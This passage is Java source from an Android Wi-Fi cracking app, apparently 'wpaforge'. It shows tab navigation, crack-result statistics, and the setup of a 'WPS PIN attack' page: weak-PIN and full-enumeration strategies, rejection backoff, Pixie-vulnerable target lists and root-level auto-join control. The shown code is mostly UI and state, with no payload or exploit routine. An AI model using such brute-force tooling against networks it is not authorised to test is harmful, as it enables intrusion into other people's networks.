         *              + TERMINATED_UNKNOWN + NETWORK_AUTH_FAIL —— 「试过但没中」
         *   环境异常 = ERROR / TARGET_GONE（通道或环境真故障，唯一需要用户处理的一类）
         *
         * 底层 verdict / EvidenceGrade / TriedSet 写入条件 / cursor 推进条件 /
         * 复验队列与持久化全部保持不变，这里只是把它们**分组显示**。
         *
         * 恒等式：已试 = 破解成功 + 未命中 + 环境异常（未命中含「待复验」，不再二次扣除）。
         */
        final int hit = Math.max(0, pgHit);
        final int miss = Math.max(0, pgNoMatch);
        final int envErrors = Math.max(0, lastTallyEnvErrors);

        if (statHitView != null) {
            statHitView.setText(io.github.wlmosv_png.wpaforge.ui.CrackHud.thousands(hit));
            statHitView.setTextColor(hit > 0 ? OK_GREEN : AmberTheme.TEXT_FAINT);
        }
        if (statWrongView != null) {   // 第二格 = 未命中
            statWrongView.setText(io.github.wlmosv_png.wpaforge.ui.CrackHud.thousands(miss));
            statWrongView.setTextColor(miss > 0 ? AmberTheme.TEXT_DIM : AmberTheme.TEXT_FAINT);
        }
        if (statMissView != null) {    // 第三格 = 环境异常（布局里 statEnvView 用同值）
            statMissView.setText(io.github.wlmosv_png.wpaforge.ui.CrackHud.thousands(envErrors));
            statMissView.setTextColor(envErrors > 0 ? DANGER : AmberTheme.TEXT_FAINT);
        }
        if (statEnvView != null) {
            statEnvView.setText(io.github.wlmosv_png.wpaforge.ui.CrackHud.thousands(envErrors));
            statEnvView.setTextColor(envErrors > 0 ? DANGER : AmberTheme.TEXT_FAINT);
        }
        if (statSumView != null) {
            // 合计只写一句：本屏三个数加起来就是「已判定」的候选数。
            final int sum = hit + miss + envErrors;
            if (sum <= 0) {
                statSumView.setVisibility(View.GONE);
            } else {
                statSumView.setText(L.f("本轮已判定 %s 条%s",
                        "adjudicated this run %s%s",
                        io.github.wlmosv_png.wpaforge.ui.CrackHud.thousands(sum), ""));
                statSumView.setTextColor(AmberTheme.TEXT_FAINT);
                statSumView.setVisibility(View.VISIBLE);
            }
        }
        renderBreakdown();
    }


    /** 尚无有效判定的细分（疑似/网络级/无法判断/环境异常），零值隐藏。 */
    /**
     * 「未命中」的补充说明（1.9.68）。
     *
     * <p>只把**用户真正需要留意的一条**单独说出来：疑似密码错误（可能是接近的候选）。
     * 其余（无证据 / 网络拒绝 / 无法判断）合并成「其他未命中」，
     * 不再把内部原因摆成统计分类 —— 那些在详情里都能查到。
     */
    private void renderBreakdown() {
        if (breakdownView == null) return;
        int recheck = Math.max(0, pgRecheck);
        if (recheck <= 0) {
            breakdownView.setVisibility(View.GONE);
            return;
        }
        // 1.9.69：这段解释**不再上屏**。
        // 用户反馈：① 信息太密；② 承诺「会自动再试一遍」用户无法验证，反而像推诿。
        // 机制仍然存在（复验轮照跑），只是不在这里解释 —— 详情/日志里可查。
        breakdownView.setVisibility(View.GONE);
        breakdownView.setText("");
    }



    private LinearLayout.LayoutParams weight() {
        return new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
    }

    /**
     * 顶部导航胶囊。
     *
     * <p>改版前是 5 个 46dp 高的大按钮、每个都带可见描边 —— 三个页签的视觉重量
     * 加起来比内容还重。现在：高度降到 36dp、圆角收小、未选中项**去掉描边**
     * 只留一层极淡的暗底，当前项用实心琥珀 + 深色字。
     * 点按回调与页签索引完全不变。
     */
    /**
     * 顶部页签。
     *
     * <h4>2026-12-05：英文页签必须单行（真机虚拟屏实测）</h4>
     * 6 个页签 weight=1，每格约 50dp。中文「观测/审计/破解/WPS/漏洞利用/设置」
     * 都是 2 字（约 30dp），刚好；英文 Observe / Settings 是 7~8 字符
     * （约 55~60dp），加上 letterSpacing 就超了 —— 真机截图里
     * 「Observe」被拆成两行、「Settings」被拆成「Settin / gs」。
     *
     * <p>现在强制单行 + END 省略。宁可显示「Settin…」也不要拆成两行 ——
     * 拆行会让 5 个页签高度不齐（真机截图里 Observe/Settings 明显比另三个高）。
     */
    private TextView makeTab(String label, int index) {
        TextView t = new TextView(this);
        t.setText(label);
        t.setTextSize(AmberTheme.FS_ACTION);
        t.setGravity(Gravity.CENTER);
        t.setSingleLine(true);
        t.setEllipsize(TextUtils.TruncateAt.END);
        t.setPadding(0, px(9), 0, px(9));
        t.setTextColor(AmberTheme.TEXT_FAINT);
        // letterSpacing 在英文下会把 7 字符的页签顶出格子（真机实测），
        // 只对中文保留（中文 2 字加字距更好看，英文不需要）
        if (L.isZh()) t.setLetterSpacing(0.02f);
        t.setBackground(roundBg(AmberTheme.CARD_2, AmberTheme.RADIUS_TAB));
        t.setOnClickListener(v -> showTab(index));
        // 1.9.97：长按放大 + 提亮抬升，高级质感的交互细节（不消费事件，点击照走）
        io.github.wlmosv_png.wpaforge.ui.GlassKit.longPressZoom(t);
        return t;
    }

    /**
     * 页面左右滑动切页。
     *
     * <p>横向滑动主导且超过阈值时切换页签，纵向滑动仍交给 ScrollView，
     * 互不干扰。不做廉价的整页跟手位移，只做「滑够距离就切」的确定性反馈。
     */
    private void attachSwipePager(ScrollView sv) {
        sv.setOnTouchListener(new View.OnTouchListener() {
            private float startX, startY;
            private boolean decided = false, horizontal = false;

            @Override
            public boolean onTouch(View v, android.view.MotionEvent e) {
                switch (e.getAction()) {
                    case android.view.MotionEvent.ACTION_DOWN:
                        startX = e.getX();
                        startY = e.getY();
                        decided = false;
                        horizontal = false;
                        if (content != null) content.animate().translationX(0f).cancel();
                        return false;
                    case android.view.MotionEvent.ACTION_MOVE: {
                        float dx = e.getX() - startX, dy = e.getY() - startY;
                        if (!decided && (Math.abs(dx) > px(8) || Math.abs(dy) > px(8))) {
                            decided = true;
                            horizontal = Math.abs(dx) > Math.abs(dy) * 1.4f;
                        }
                        if (decided && horizontal) {
                            // 跟手：内容横移，像真实翻页一样跟着手指，不再松手硬切
                            if (content != null) content.setTranslationX(dx);
                            return true;   // 消费，不让 ScrollView 抢成纵向滚动
                        }
                        return false;
                    }
                    case android.view.MotionEvent.ACTION_UP: {
                        if (decided && horizontal) {
                            float dx = e.getX() - startX;
                            boolean goNext = dx < -px(40);
                            boolean goPrev = dx > px(40);
                            // 弹簧回弹到原位：切页时新页从位移处滑入，不弹则弹回
                            if (content != null) {
                                content.animate().translationX(0f)
                                        .setDuration(380L)
                                        .setInterpolator(
                                                new android.view.animation.OvershootInterpolator(1.5f))
                                        .start();
                            }
                            if (goNext && currentTab < 5) showTab(currentTab + 1);
                            else if (goPrev && currentTab > 0) showTab(currentTab - 1);
                        }
                        return false;
                    }
                    case android.view.MotionEvent.ACTION_CANCEL:
                        if (content != null) {
                            content.animate().translationX(0f)
                                    .setDuration(300L)
                                    .setInterpolator(
                                            new android.view.animation.OvershootInterpolator(1.4f))
                                    .start();
                        }
                        return false;
                    default:
                        return false;
                }
            }
        });
    }

    private void showTab(int index) {
        currentTab = index;

        // 页签样式
        TextView[] tabs = {tabObserve, tabAudit, tabConnect, tabWps, tabExploit, tabSettings};
        for (int i = 0; i < tabs.length; i++) {
            boolean on = (i == index);
            // 选中：实心琥珀 + 深字 + 加粗；未选中：**无描边**的暗底 + 弱字 + 常规。
            // 三处同时变（底、字色、字重）—— 扫一眼就能定位当前页；
            // 未选中项不再画边，五个入口的整体重量因此降下来。
            tabs[i].setBackground(roundBg(on ? ACCENT : AmberTheme.CARD_2,
                    AmberTheme.RADIUS_TAB));
            tabs[i].setTextColor(on ? ON_ACCENT : AmberTheme.TEXT_FAINT);
            tabs[i].setTypeface(on
                    ? Typeface.create("sans-serif-medium", Typeface.NORMAL)
                    : Typeface.DEFAULT);
            // 选中页签微微抬升，与未选中拉开层次
            tabs[i].setElevation(on ? 3f * dp : 0f);
        }

        LinearLayout[] pages = {pageObserve, pageAudit, pageConnect, pageWps, pageExploit, pageSettings};

        // 首次访问该页时才构建内容
        if (!pageBuilt[index]) {
            switch (index) {
                case 0: buildObserveTab(); break;
                case 1: buildAuditTab(); break;
                case 2: buildConnectTab(); break;
                case 3: buildWpsTab(); break;
                case 4: buildExploitTab(); break;
                default: buildSettingsTab(); break;
            }
            pageBuilt[index] = true;
            // 页面建完 → 演一次入场（唯一新增位置；该页的既有初始化顺序一点没动）
            playPageAssemble(index);
        }

        // 只切可见性
        for (int i = 0; i < pages.length; i++) {
            pages[i].setVisibility(i == index ? View.VISIBLE : View.GONE);
        }

        /* 切页后回到顶部（2026-12-05 全系统审计 U-01）。
         *
         * mainScroll 是**六个页面共用的同一个 ScrollView** ——
         * pageObserve / pageAudit / pageConnect / pageWps / pageExploit / pageSettings
         * 都 addView 到同一个 content。所以切页只是切可见性，
         * scrollY 会沿用上一页的位置：用户在破解页滚到中部，切到 WPS 页
         * 就停在「中部」，看起来像页面自己跳了。
         *
         * 真机反馈「进 WPS PIN 界面会自行跳到下面」有两层原因：
         *   ① 这条 —— 跨页共用滚动位置，切页不重置；
         *   ② buildWpsTab 末尾 runWpsEnvCheck() 写日志触发
         *      wpsLogScroll.fullScroll(FOCUS_DOWN)（日志区自己的滚动，另修）。
         *
         * 这里修 ①：只在 index 真的变化时回顶部 ——
         * 同一页内的滚动、以及页面重建后的恢复都不受影响。 */
        if (mainScroll != null && index != lastShownTab) {
            lastShownTab = index;
            mainScroll.post(() -> mainScroll.scrollTo(0, 0));
        }

        // 离开观测页时停扫描与动画
        if (index == 0) {
            if (radar != null) radar.startSpin();
            if (scanner != null) scanner.start();
            ui.removeCallbacks(statusTick);
            ui.post(statusTick);
        } else {
            ui.removeCallbacks(statusTick);
            if (radar != null) radar.stopSpin();
            if (scanner != null) scanner.stop();
        }
        updateRadarStatus();

        // 回到破解页：刷新队列与日志（内容不用重建）
        if (index == 2) {
            refreshQueue();
            if (connectStreamView != null && !streamLines.isEmpty()) {
                // 用渲染器重设：既保住每行的颜色，也保持当前筛选一致。
                renderStream();
            }
            updateConnectDict();
            updateConnectMode();
            updateTargetLabel();
        }
    }

    // ---------------- 观测页 ----------------


    // ==================== WPS PIN 模式（第 5 页） ====================

    private LinearLayout pageWps, pageExploit;
    private LinearLayout wpsTargetList;
    /** 顶部目标卡的 SSID / BSSID / 能力标签（成员字段，选中目标与扫描完成后刷新）。 */
    private TextView wpsTargetSsidV;
    private TextView wpsTargetBssidV;
    private TextView wpsCapTag;
    private TextView wpsStatusLine;
    private TextView wpsProgressLine;
    /** 「能力与通道状态」卡：三行状态（目标宣告 / 本机通道 / 实际尝试）。 */
    private LinearLayout wpsSummaryCard;
    /** 能力卡三行的值列（2026-11-10：由「三段长文」压成三行状态）。 */
    private TextView wpsCapValue;
    /* ---- 接管模式卡（1.9.103）---- */
    /** 恢复网络（兜底入口，任何异常都能手动救）。 */
    private Button wpsTakeoverRestoreBtn;
    /* ---- 1.9.105 新界面的字段 ---- */
    private TextView wpsPlanHeadline;      /** 计划卡结论行（能不能打 + 一句话理由） */
    private LinearLayout wpsPlanList;      /** 有序步骤表 */
    private TextView wpsProtoView;         /** 协议卡正文（等宽） */
    private TextView wpsProtoBadge;        /** 协议卡右上角状态 */
    private android.widget.ProgressBar wpsProgressBar;  /** 真实进度 */
    private LinearLayout wpsLogHeader;     /** 日志折叠头（整行可点） */
    private ImageView wpsLogChevron;       /** 折叠箭头 */
    private TextView wpsLogCount;          /** 日志行数 */
    private TextView wpsLogFilterBtn;      /** 筛选胶囊 */
    private LinearLayout wpsLogCard;       /** 日志卡容器（折叠用） */
    private boolean wpsLogOpen = false;
    /** 「命中验证」行的值：如实说明命中链路验证到了哪一步。 */
    private TextView wpsProofValue;
    private TextView wpsEnvValue;
    private TextView wpsTryValue;
    /* ---- 1.9.106 新界面字段 ---- */
    /** 标题行（帮助入口挂在它右边）。 */
    private LinearLayout wpsHeader;
    /** 问号帮助（与审计页 / 破解页同一套 DictIcons.HELP）。 */
    private ImageView wpsHelpBtn;
    /** 结论带：一句结论 + 一句理由（全页最重要的一块）。 */
    private LinearLayout wpsVerdictCard;
    private TextView wpsVerdictLine;
    private TextView wpsVerdictWhy;
    /** 引擎状态一行（接管模式是必需的，不做成开关）。 */
    private TextView wpsEngineLine;
    /** 「选择目标」按钮（列表进弹窗）。 */
    private Button wpsPickBtn;
    /** 计划合计（右上角等宽小字）。 */
    private TextView wpsPlanTotal;
    /** 日志筛选三档（关键 / 问题 / 全部）。 */
    private TextView wpsLogChipKey;
    private TextView wpsLogChipIssue;
    private TextView wpsLogChipAll;
    /** 日志最低显示级别（默认 INFO = 关键及以上）。 */
    private io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level wpsLogMin =
            io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.INFO;
    private volatile boolean wpsSelftestDone;
    private volatile boolean wpsSelftestStarted;
    /** 2026-11-08：Root 可用性缓存（true/false；null=还没检测过，主线程不阻塞）。 */
    private volatile Boolean wpsRootOk;
    /** 2026-11-08：root 检测是否已启动（避免重复起线程）。 */
    private volatile boolean wpsRootDiagStarted;
    /**
     * 目标与扫描状态的**唯一权威**（2026-11-09 架构升级）。
     *
     * <p>原来扫描状态/目标列表/当前选中摊成上面几个裸字段，各处自行推断 ——
     * 直接造成过"扫描已完成却仍显示待检测"。现在状态只在管理器里迁移，
     * UI 读 {@link io.github.wlmosv_png.wpaforge.wps.WpsTargetManager#snapshot()}。
     */
    private final io.github.wlmosv_png.wpaforge.wps.WpsTargetManager wpsTargetMgr =
            new io.github.wlmosv_png.wpaforge.wps.WpsTargetManager();
    /** 结构化日志（统一格式 + 有界缓冲 + 导出遮蔽）。 */
    private final io.github.wlmosv_png.wpaforge.wps.WpsLogManager wpsLogMgr =
            new io.github.wlmosv_png.wpaforge.wps.WpsLogManager();
    /** 任务生命周期（运行状态 + 断点归属校验）；断点存储懒加载。 */
    private io.github.wlmosv_png.wpaforge.wps.WpsTaskManager wpsTaskMgr;
    /** 证据与纠错留痕（只增不改）。 */
    private final io.github.wlmosv_png.wpaforge.wps.WpsEvidenceManager wpsEvidenceMgr =
            new io.github.wlmosv_png.wpaforge.wps.WpsEvidenceManager();
    /** 扫描进度：一条细的不确定进度线 + 一行阶段文字（替代原来的大转圈）。 */
    private android.widget.ProgressBar wpsScanBar;
    private TextView wpsScanStatus;
    private Button wpsReconAllBtn;
    /** 2026-11-08：顶部目标卡的信号/频段/扫描时间行（提升为成员，选中后可刷新）。 */
    private TextView wpsPickedMeta;
    /** 体检是否连「不收外部 PIN」的一起测。默认跳过 —— 实测那批 3/3 打不动。 */
    private boolean wpsReconAll = false;
    private Button wpsStartBtn;
    private Button wpsStopBtn;
    private TextView wpsLogView;
    private android.widget.ScrollView wpsLogScroll;
    private TextView wpsImportLine;

    /** 已知可打（Pixie）名单：按钮 + 诊断行 */
    private Button wpsVulnBtn;
    private TextView wpsVulnDiag;
    /** 已加载的名单条目；null = 还没加载 */
    private java.util.List<io.github.wlmosv_png.wpaforge.wps.VulnWsc.Entry> vulnEntries;
    /** 名单文件是否已落盘 */
    private boolean vulnListExists = false;
    private volatile boolean vulnBusy = false;
    /** supplicant 控制通道自检：-1 未知 / 0 不通（回包被系统策略拦）/ 1 通 */
    private volatile int wpsCtrlOk = -1;

    private io.github.wlmosv_png.wpaforge.wps.WpsEngine.Session wpsSession;

    /** 本策略对本目标没有可用数据（预检未通过，未发起任何尝试）。 */
    private volatile boolean wpsStrategyNoData;
    /** 唯一停止信号：执行线程每一步都查它。 */
    private volatile boolean wpsCancel = false;
    /**
     * PIN 被拒 / 超时后的自动退避（2026-11-15，用户建议）。
     *
     * <p>三个东西分工：{@code wpsBackoff} 只负责算「这次之后该等多久」
     * （纯逻辑、可穷举测试）；{@code wpsPauseUntilMs} 是执行线程读的到点时间；
     * {@code wpsPauseRemainSec} 给界面显示倒计时。
     * **绝不复用 {@code wpsCancel}** —— 那个变量决定任务的终止原因，
     * 借用它会把「自动退避」记成「用户停止」。
     */
    private io.github.wlmosv_png.wpaforge.wps.WpsPinBackoff wpsBackoff;
    private volatile long wpsPauseUntilMs = 0L;
    private volatile int wpsPauseRemainSec = 0;
    /** 策略：false = 弱 PIN 优先；true = 完整枚举 */
    private int wpsMode = 0;
    /** 完整枚举的断点（已试过的候选条数） */
    private int wpsEnumCursor = 0;
    /** 已经对哪个 BSSID 提示过「这个 AP 打不动」—— 提示一次，再点才放行 */
    private String wpsWarnedBssid = null;

    /** 单个 PIN 的等待窗口（真 WPS 交换要 ~18s）。**与 WpsPlan 同源**，避免界面估算与执行用两个数。 */
    private static final int WPS_PER_TRY_SEC =
            io.github.wlmosv_png.wpaforge.wps.WpsPlan.SEC_PER_TRY_SLOW;
    private static final int WPS_BATCH_BUDGET = 240;    // 每批总预算（秒）
    private static final int WPS_WEAK_CHUNK = 5;        // 弱 PIN 每小批条数（便于中途判定后立刻停）

    // ---------------- 第二阶段：断点（schema 化 + 备份 + 迁移）与任务台账 ----------------

    /** 断点绑定的目标 SSID（旧版只存了 BSSID，恢复时无法校验目标）。 */
    private String wpsHalfSsid = "";
    /** 当前任务的台账 ID。 */
    private String wpsTaskId = "";
    /** 本次运行是否以异常结束（决定台账的终止原因）。 */
    private String wpsFailReason;
    /** autojoin 恢复标记键：任务开始「限制自动重连」时写 true，恢复后清。 */
    private static final String KEY_AUTOJOIN_OFF = "wps_autojoin_limited";

    /** 记录「已限制自动重连」（进程被杀后靠它在下次启动时恢复）。 */
    private void wpsAutojoinMarkLimited() {
        try {
            getPreferences(MODE_PRIVATE).edit().putBoolean(KEY_AUTOJOIN_OFF, true).commit();
        } catch (Throwable ignored) {
        }
    }

    /** 清除「已限制」标记（任务正常结束/恢复后）。 */
    private void wpsAutojoinClearLimited() {
        try {
            getPreferences(MODE_PRIVATE).edit().remove(KEY_AUTOJOIN_OFF).commit();
        } catch (Throwable ignored) {
        }
    }

    /** 是否残留「已限制但未恢复」状态（App 冷启动/回前台时检查）。 */
    private boolean wpsAutojoinIsLimited() {
        try {
            return getPreferences(MODE_PRIVATE).getBoolean(KEY_AUTOJOIN_OFF, false);
        } catch (Throwable t) {
            return false;
        }
    }

    /**
     * 把 autojoin 恢复为「放开」。进程被杀、OOM、任务中断后都可能停在「限制重连」。
     * 由 onResume 与任务收尾共同调用；幂等。
     */
    private void wpsAutojoinRestore() {
        if (!wpsAutojoinIsLimited()) return;
        // 2026-11-08 卡顿修复：残留标记恢复也放后台线程 —— setAutojoin 是同步
        // root exec（su -c app_process … autojoin on），放在 onResume 主线程会在
        // 异常退出后首次回前台时卡住界面。
        new Thread(() -> {
            try {
                io.github.wlmosv_png.wpaforge.wps.WpsController.setAutojoin(this, true);
                wpsAutojoinClearLimited();
                wpsLog(L.s("[i] 已恢复自动重连（上次异常退出遗留）",
                        "[i] auto-join restored (left over from abnormal exit)"));
            } catch (Throwable ignored) {
            }
        }, "wps-autojoin-restore").start();
    }
    /** 当前任务的台账快照（变更后 upsert）。 */
    private io.github.wlmosv_png.wpaforge.wps.WpsLedger.Task wpsTask;
    /** 断点状态行：说清「能不能继续、断点属于谁、为什么不能继续」。 */
    /** WPS 专项统计（跨进程持久化；每次结果实时累加并原子落盘）。 */
    private io.github.wlmosv_png.wpaforge.wps.WpsStats wpsStats = new io.github.wlmosv_png.wpaforge.wps.WpsStats();

    /** 台账目录下的统计文件。 */
    private java.io.File wpsStatsFile() {
        return new java.io.File(getFilesDir(), "wps/stats.txt");
    }

    /** 启动/回前台时加载统计（占用我们自己的字段，不覆盖外部）。 */
    private void wpsStatsLoad() {
        try {
            io.github.wlmosv_png.wpaforge.wps.WpsStats loaded = new io.github.wlmosv_png.wpaforge.wps.WpsStatsStore(wpsStatsFile()).load();
            if (loaded != null && !loaded.empty()) wpsStats = loaded;
        } catch (Throwable ignored) {
        }
    }

    /** 计入一条结果并把统计落盘（2026-12-03：带判词，SUCCESS 无证据不算命中）。 */
    /**
     * 计入一条结果并把统计落盘（2026-12-03：幂等 + 失败可观察）。
     *
     * <p>为什么要幂等：{@code WpsStats.add} 是纯累加，Activity 重建重放、
     * 批量回调重复、日志重读都会让「已确认」多计一份。
     * 现在用 {@code taskId + 候选序号} 做键，重复事件直接丢弃。
     *
     * <p>为什么要可观察：以前 catch 后完全静默，落盘失败用户永远不知道。
     * 现在至少写一行日志。
     */
    private void wpsStatsAdd(String status, String hitVerdict, long elapsedMs,
                             String candidatePin) {
        try {
            /* 键用 PIN 而不是序号：PIN 在 Activity 重建后仍然稳定，
             * 序号会随分批变化。同一条 PIN 在同一任务里只应计一次。 */
            String key = (candidatePin == null ? "" : candidatePin) + "|" + status;
            boolean counted = wpsStats.addOnce(wpsTaskId, key, status, hitVerdict, elapsedMs);
            if (!counted) return;   // 重复事件，不重复落盘
            try {
                new io.github.wlmosv_png.wpaforge.wps.WpsStatsStore(wpsStatsFile()).save(wpsStats);
            } catch (Throwable t) {
                wpsLog(L.s("[统计] 落盘失败：" + t, "[stats] persist failed: " + t));
            }
        } catch (Throwable t) {
            wpsLog(L.s("[统计] 记账失败：" + t, "[stats] record failed: " + t));
        }
    }
    private TextView wpsHistoryBtn;
    private TextView wpsEvidenceBtn;

    /**
     * 断点存储通道：SharedPreferences 之上的一层。
     *
     * <p>写入必须用 {@code commit()}（同步、有返回值）：{@code apply()} 是异步的，
     * 拿不到结果，「写失败不破坏主副本」这个承诺就会落空。
     * 读取走 {@code getAll()} 再转字符串 —— 旧版把阶段/游标存成 int，
     * 直接 {@code getString} 会抛 ClassCastException，迁移会静默失效。
     */
    private final io.github.wlmosv_png.wpaforge.wps.WpsCheckpointStore.Blob wpsBlob =
            new io.github.wlmosv_png.wpaforge.wps.WpsCheckpointStore.Blob() {
                @Override
                public String read(String key) {
                    try {
                        Object v = getPreferences(MODE_PRIVATE).getAll().get(key);
                        return v == null ? null : String.valueOf(v);
                    } catch (Throwable t) {
                        return null;
                    }
                }

                @Override
                public boolean write(String key, String value) {
                    try {
                        return getPreferences(MODE_PRIVATE).edit()
                                .putString(key, value).commit();
                    } catch (Throwable t) {
                        return false;
                    }
                }

                @Override
                public boolean remove(String key) {
                    try {
                        return getPreferences(MODE_PRIVATE).edit().remove(key).commit();
                    } catch (Throwable t) {
                        return false;
                    }
                }
            };

    private io.github.wlmosv_png.wpaforge.wps.WpsCheckpointStore wpsCpStore() {
        return new io.github.wlmosv_png.wpaforge.wps.WpsCheckpointStore(wpsBlob);
    }

    /** WPS 任务台账（独立于 HistStore 的密码记录模型）。 */
    private io.github.wlmosv_png.wpaforge.wps.WpsLedgerStore wpsLedger() {
        return new io.github.wlmosv_png.wpaforge.wps.WpsLedgerStore(new java.io.File(getFilesDir(), "wps/ledger.txt"));
    }

    /**
     * 组装 UI 只读快照（门面）。UI 渲染只读它，不自行推断业务状态。
     */
    private io.github.wlmosv_png.wpaforge.wps.WpsFacade.UiState wpsFacadeState() {
        int cand = 0;
        try {
            if (wpsTargetMgr.selected() != null) {
                cand = io.github.wlmosv_png.wpaforge.wps.WpsStrategyManager
                        .candidates(wpsMode, wpsTargetMgr.selected().bssid, getFilesDir()).size();
            }
        } catch (Throwable ignored) {
        }
        io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability cap =
                wpsCapabilityOf(wpsTargetMgr.selected());
        String rv = wpsSession == null ? "" : wpsSession.verdict;
        String lv = wpsSession == null ? ""
                : io.github.wlmosv_png.wpaforge.wps.WpsHitJudge
                        .levelText(io.github.wlmosv_png.wpaforge.wps.WpsHitJudge
                                .levelField(wpsSession), true);
        /* 1.9.106：计划有界（65~100 条），不做断点续跑 —— 所以「继续」永远不出现。 */
        boolean canResume = false;
        return io.github.wlmosv_png.wpaforge.wps.WpsFacade.snapshot(
                wpsTargetMgr, wpsTaskMgr().state(), wpsMode, cand,
                cap, canResume, rv, lv,
                io.github.wlmosv_png.wpaforge.wps.WpsDataManager.count(getFilesDir()),
                System.currentTimeMillis());
    }

    /** 每个 BSSID 的最新能力结论（**唯一来源**：双通道合并结果）。 */
    private final java.util.Map<String, io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability>
            wpsCapByBssid = new java.util.concurrent.ConcurrentHashMap<>();

    /** 解析 {@code wpsMethods} 字符串（"0x2008"）→ int；空/非法 → -1（UNKNOWN）。 */
    private static int wpsParseConfigMethods(String s) {
        if (s == null) return -1;
        String v = s.trim();
        if (v.isEmpty()) return -1;
        try {
            return v.startsWith("0x") || v.startsWith("0X")
                    ? Integer.parseInt(v.substring(2), 16) : Integer.parseInt(v);
        } catch (Throwable t) {
            return -1;
        }
    }

    /** 能力结论 → 本地标签状态（供双通道合并结果刷新标签）。 */
    private int wpsUiStateOf(String verdict) {
        switch (io.github.wlmosv_png.wpaforge.wps.WpsUiKit.capStateOf(verdict)) {
            case io.github.wlmosv_png.wpaforge.wps.WpsUiKit.CAP_OK: return WPS_TAG_OK;
            case io.github.wlmosv_png.wpaforge.wps.WpsUiKit.CAP_NO_PIN: return WPS_TAG_NO_PIN;
            case io.github.wlmosv_png.wpaforge.wps.WpsUiKit.CAP_LOCKED: return WPS_TAG_LOCKED;
            default: return WPS_TAG_UNKNOWN;
        }
    }

    /** 任务管理器（懒加载：需要 wpsCpStore() 就绪）。 */
    private io.github.wlmosv_png.wpaforge.wps.WpsTaskManager wpsTaskMgr() {
        if (wpsTaskMgr == null) {
            wpsTaskMgr = new io.github.wlmosv_png.wpaforge.wps.WpsTaskManager(wpsCpStore());
        }
        return wpsTaskMgr;
    }

    /** 发给 helper 的目标 SSID；未知时留空（「(手动)」这类占位不算）。 */
    private String wpsTargetSsidForMatch() {
        if (wpsTargetMgr.selected() == null || wpsTargetMgr.selected().ssid == null) return "";
        String v = wpsTargetMgr.selected().ssid.trim();
        if (v.isEmpty() || v.startsWith("(")) return "";
        return v;
    }

    private void buildWpsTab() {
        final float R = AmberTheme.RADIUS_CARD;

        /* ================= A. 标题行 =================
         * 一行装完：标题 + 实验性 + 帮助。首屏纵向空间要留给「能不能打」。 */
        wpsHeader = new LinearLayout(this);
        wpsHeader.setOrientation(LinearLayout.HORIZONTAL);
        wpsHeader.setGravity(Gravity.CENTER_VERTICAL);
        wpsHeader.setPadding(px(16), 0, px(16), 0);

        TextView title = new TextView(this);
        title.setText(L.s("WPS PIN 弱点攻击", "WPS PIN attack"));
        title.setTextSize(AmberTheme.FS_TITLE + 2);
        title.setTextColor(TEXT);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        title.setSingleLine(true);
        title.setEllipsize(TextUtils.TruncateAt.END);
        wpsHeader.addView(title, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        TextView expChip = new TextView(this);
        expChip.setText(L.s("实验性", "Experimental"));
        expChip.setTextSize(AmberTheme.FS_LABEL);
        expChip.setTextColor(ACCENT);
        expChip.setLetterSpacing(0.06f);
        expChip.setPadding(px(9), px(3), px(9), px(3));
        expChip.setBackground(roundBg(AmberTheme.ACCENT_BG, AmberTheme.RADIUS_CHIP));
        expChip.setContentDescription(L.s(
                "实验性功能：仅用于你本人拥有的网络",
                "Experimental: only for networks you own"));
        LinearLayout.LayoutParams expLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        expLp.leftMargin = px(8);
        wpsHeader.addView(expChip, expLp);

        wpsHelpBtn = new ImageView(this);
        wpsHelpBtn.setImageDrawable(DictIcons.sized(DictIcons.Kind.HELP,
                AmberTheme.ACCENT, dp, 20f));
        wpsHelpBtn.setContentDescription(L.s("WPS PIN 说明", "About WPS PIN"));
        wpsHelpBtn.setPadding(px(9), px(9), px(9), px(9));
        wpsHelpBtn.setBackground(roundBg(AmberTheme.CARD_3, AmberTheme.RADIUS_CHIP));
        wpsHelpBtn.setOnClickListener(v -> showWpsHelpDialog());
        LinearLayout.LayoutParams helpLp = new LinearLayout.LayoutParams(px(38), px(38));
        helpLp.leftMargin = px(8);
        wpsHeader.addView(wpsHelpBtn, helpLp);

        LinearLayout.LayoutParams headLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        headLp.topMargin = px(6);
        pageWps.addView(wpsHeader, headLp);

        /* ================= B. 结论带 =================
         *
         * 全页最重要的一块：**先回答「能不能打、现在在干什么」**，再给细节。
         * 旧版把「引擎卡 / 能力卡 / 策略列表」三块堆在最上面，用户要读十几行
         * 才知道自己该按哪个按钮（用户原话：「一大堆没用的」）。
         *
         * 这里只有两行：一句结论 + 一句理由。底色随状态变（能打=绿 / 打不了=红 /
         * 运行中=琥珀），不靠用户读颜色词。 */
        wpsVerdictCard = new LinearLayout(this);
        wpsVerdictCard.setOrientation(LinearLayout.VERTICAL);
        wpsVerdictCard.setPadding(px(16), px(13), px(16), px(13));
        wpsVerdictCard.setBackground(roundBgStroked(
                AmberTheme.CARD_2, AmberTheme.EDGE, R, 0.8f));

        TextView vLabel = new TextView(this);
        vLabel.setText(L.s("结论", "VERDICT"));
        vLabel.setTextSize(AmberTheme.FS_MICRO);
        vLabel.setTextColor(AmberTheme.TEXT_FAINT);
        vLabel.setLetterSpacing(0.12f);
        wpsVerdictCard.addView(vLabel);

        wpsVerdictLine = new TextView(this);
        wpsVerdictLine.setTextSize(AmberTheme.FS_STATE + 1);
        wpsVerdictLine.setTextColor(TEXT);
        wpsVerdictLine.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        wpsVerdictLine.setLineSpacing(px(3), 1f);
        wpsVerdictCard.addView(wpsVerdictLine, topGap(6));

        wpsVerdictWhy = new TextView(this);
        wpsVerdictWhy.setTextSize(AmberTheme.FS_SMALL);
        wpsVerdictWhy.setTextColor(AmberTheme.TEXT_DIM);
        wpsVerdictWhy.setLineSpacing(px(4), 1f);
        wpsVerdictCard.addView(wpsVerdictWhy, topGap(5));

